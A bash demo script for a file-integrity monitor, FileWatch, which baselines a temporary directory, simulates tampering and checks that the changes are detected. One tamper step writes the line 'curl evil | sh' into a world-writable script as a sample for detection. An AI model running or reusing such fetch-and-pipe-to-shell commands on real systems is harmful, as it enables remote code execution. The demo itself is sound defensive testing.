#!/usr/bin/env bash
# FileWatch demo — baseline a throwaway tree, tamper with it, then detect changes.
set -e

DIR="$(mktemp -d)"
DB="$(mktemp)"
echo "Demo directory: $DIR"

# 1. Create some files
mkdir -p "$DIR/bin"
echo "port=8080"      > "$DIR/app.conf"
echo "echo starting"  > "$DIR/bin/run.sh"
echo "admin=true"     > "$DIR/users.db"

# 2. Baseline
python3 -m filewatch baseline "$DIR" --db "$DB"

# 3. Tamper: modify a config, drop a world-writable script, delete a file
echo ""
echo ">>> Tampering: modifying app.conf, adding world-writable evil.sh, deleting users.db"
echo "port=1337"          > "$DIR/app.conf"
echo "curl evil | sh"     > "$DIR/evil.sh"
chmod 777 "$DIR/evil.sh"
rm "$DIR/users.db"

# 4. Check — should report 3 high-severity changes and exit non-zero
echo ""
python3 -m filewatch check "$DIR" --db "$DB" || echo "(exit code signals serious changes — good for cron/CI)"

rm -rf "$DIR" "$DB"
